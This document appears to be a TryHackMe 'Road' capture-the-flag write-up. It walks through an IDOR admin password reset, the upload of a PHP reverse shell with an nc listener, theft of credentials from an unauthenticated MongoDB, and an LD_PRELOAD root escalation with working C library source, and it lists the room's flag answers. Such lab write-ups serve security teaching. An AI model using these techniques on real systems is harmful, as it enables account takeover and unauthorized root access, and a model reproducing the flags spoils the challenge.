---
tags:
  - CTF
  - TryHackMe
  - writeup
  - burpsuite
  - file-upload
  - idor
  - include
  - ld-preload
  - linux
  - mongodb
  - privesc
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 63191e4ece37523c9fe6bb62a5364d45
  root: 3a62d897c40a815ecbe267df2f533ac6
---

# Road — TryHackMe

## Summary
A Sky Couriers shipment tracking web app. Admin email leaks on the profile page; Burp Suite intercept allows IDOR on the password reset form to hijack the admin account. Admin panel enables file uploads — upload a PHP reverse shell. On the box, an unauthenticated local MongoDB instance contains credentials for `webdeveloper`. That user has `sudo` on a backup binary with `env_keep+=LD_PRELOAD` preserved — compile a malicious shared library and preload it to get root.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `63191e4ece37523c9fe6bb62a5364d45` |
| Root flag | `3a62d897c40a815ecbe267df2f533ac6` |

---

## Enumeration
```bash
echo "<IP> sky.thm" >> /etc/hosts

nmap -sCV -T4 <IP>
# 22/SSH, 80/HTTP (Apache — Sky Couriers)

# Browse to http://sky.thm
# Register a user account
# Profile page shows: "Only admin can change profile photo"
# Admin email visible in cleartext on the page: admin@sky.thm
```

---

## Step 1 — IDOR: Reset Admin Password via Burp Suite

The password reset form has a `uname` (username) field that is **greyed out** in the browser but still sent in the POST request. Intercept with Burp Suite and modify it.

```
POST /v2/lostpassword.php
Content-Type: application/x-www-form-urlencoded

uname=admin@sky.thm&npass=Password123&cpass=Password123
```

Change the `uname` field from your own email to `admin@sky.thm`. The server accepts it — admin password is now reset.

> [!tip] Greyed-Out Fields Are Not Security Controls
> Disabled/greyed-out HTML form fields are still sent in the POST body. Always intercept with Burp and check for hidden or disabled parameters that control authorization (username, role, email).

```bash
# Log in at /v2/admin/login.php
# Email: admin@sky.thm
# Password: Password123
```

---

## Step 2 — Admin File Upload → RCE → www-data Shell

As admin, the profile image upload is now accessible.

```bash
# Upload pentestmonkey PHP reverse shell as profile image
# The upload path is predictable: /v2/profileimages/<filename>

nc -lvnp 4444

# Trigger shell
curl http://sky.thm/v2/profileimages/shell.php
# Shell as www-data
```

---

## Step 3 — MongoDB Enumeration → webdeveloper Credentials

```bash
# Post-shell enumeration
cat /etc/passwd | grep -v nologin
# Users: webdeveloper, root

# Check running services
ss -tlnp
# MongoDB running on 127.0.0.1:27017 (no auth)

> [!note] Unauthenticated MongoDB
> MongoDB ships with no authentication by default. After getting a shell, always check `ss -tlnp` for port 27017 and try `mongo` with no flags. The `backup` database is a common location for plaintext credentials.

# Connect to MongoDB
mongo

> show dbs
# admin  backup  config  local

> use backup
> show collections
# user

> db.user.find().pretty()
# Returns: { username: "webdeveloper", password: "<cleartext_password>" }
```

---

## Step 4 — SSH as webdeveloper → User Flag

```bash
ssh webdeveloper@<IP>
# Password: <from MongoDB>

cat ~/user.txt
# 63191e4ece37523c9fe6bb62a5364d45
```

---

## Step 5 — LD_PRELOAD Privesc → Root

```bash
sudo -l
# Matching Defaults entries for webdeveloper on sky:
#   env_reset, mail_badpass, env_keep+=LD_PRELOAD
#
# User webdeveloper may run the following commands on sky:
#   (ALL : ALL) NOPASSWD: /usr/bin/sky_backup_utility

# env_keep+=LD_PRELOAD means the LD_PRELOAD env var is preserved
# when running sudo. LD_PRELOAD loads a shared library before all others.
# We create a malicious .so that drops a root shell.
```

> [!warning] LD_PRELOAD in env_keep Nullifies Sudo Restrictions
> If `env_keep+=LD_PRELOAD` appears in `sudo -l` output, the allowed command is irrelevant -- you control what code runs before the binary even starts. This is an instant root path regardless of what binary is permitted.

### Compile malicious shared library

```c
// shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");  // prevent infinite loop
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

```bash
# Compile
gcc -fPIC -shared -o /tmp/shell.so shell.c -nostartfiles

# Execute — preload our library before sky_backup_utility runs
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/sky_backup_utility

# Root shell drops
whoami
# root

cat /root/root.txt
# 3a62d897c40a815ecbe267df2f533ac6
```

---

## Attack Chain Summary

```
Sky Couriers web app (port 80)
  → Register user → admin email leaks on profile page
  → Burp intercept password reset → IDOR: change uname to admin@sky.thm
  → Login as admin → profile image upload unlocked
  → Upload PHP reverse shell → www-data shell

  → Unauthenticated MongoDB on localhost:27017
  → backup.user collection → webdeveloper:password in cleartext
  → SSH as webdeveloper → user flag

  → sudo -l: env_keep+=LD_PRELOAD + sky_backup_utility (NOPASSWD)
  → Compile shell.c → shell.so
  → sudo LD_PRELOAD=/tmp/shell.so /usr/bin/sky_backup_utility
  → root shell → root flag
```

---

## Key Concepts

**IDOR via Burp Suite intercept on greyed-out form fields**
Greyed-out fields in HTML are a UI restriction, not a security control. The browser sends them in the POST body regardless. Intercepting with Burp Suite reveals the `uname` parameter and allows it to be changed to any target account — in this case the admin email visible on the profile page. Classic Broken Object Level Authorization (BOLA/IDOR).

**Unauthenticated MongoDB**
MongoDB ships with no authentication by default. Any local process (or anyone with a shell on the box) can connect to `127.0.0.1:27017` and read all databases. The `backup` database containing plaintext credentials is a common pattern in misconfigured deployments. Running `mongo` with no flags connects immediately.

**LD_PRELOAD privesc**
`LD_PRELOAD` tells the dynamic linker to load a specified shared library before any others when a program starts. If `env_keep+=LD_PRELOAD` is set in sudoers, this variable persists when running sudo commands. Compile a `.so` that calls `setuid(0); setgid(0); system("/bin/bash")` in its `_init()` function, then preload it before the allowed binary — the binary runs as root and loads your code first.

The `unsetenv("LD_PRELOAD")` call inside the exploit is important — without it, bash would also inherit LD_PRELOAD and spawn another shell endlessly.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning |
| Burp Suite | Intercept and modify POST request (IDOR) |
| `mongo` | Unauthenticated MongoDB CLI |
| `gcc -fPIC -shared` | Compile shared library for LD_PRELOAD |
| `ssh` | Access as webdeveloper |
| `nc` | Reverse shell listener |

---

## Lessons Learned

1. **Greyed-out fields are not hidden fields.** UI controls that disable input still send the field in the POST body. Any sensitive parameter (username, role, email) in a form should be validated server-side, not controlled by client-side HTML attributes.

2. **MongoDB with no authentication is a critical finding.** The default MongoDB installation has no auth. If it's accessible from any shell on the box (or worse, from the network), it's an immediate credential exposure risk. Enable auth and bind to localhost if internal use only.

3. **`env_keep+=LD_PRELOAD` in sudoers nullifies the point of sudo restrictions.** Allowing a user to preserve LD_PRELOAD while running any sudo command effectively gives them root — they control what code runs inside any allowed binary. This misconfiguration is well-documented and should never appear in production sudoers files.

4. **Predictable upload paths are a separate vulnerability from file upload bypass.** Even if the server validates file type, if the upload destination is guessable (`/v2/profileimages/<original_filename>`), an attacker can trigger execution by navigating directly to the uploaded file.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `Burp Suite` | HTTP proxy / request manipulation |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Road | Pwned*
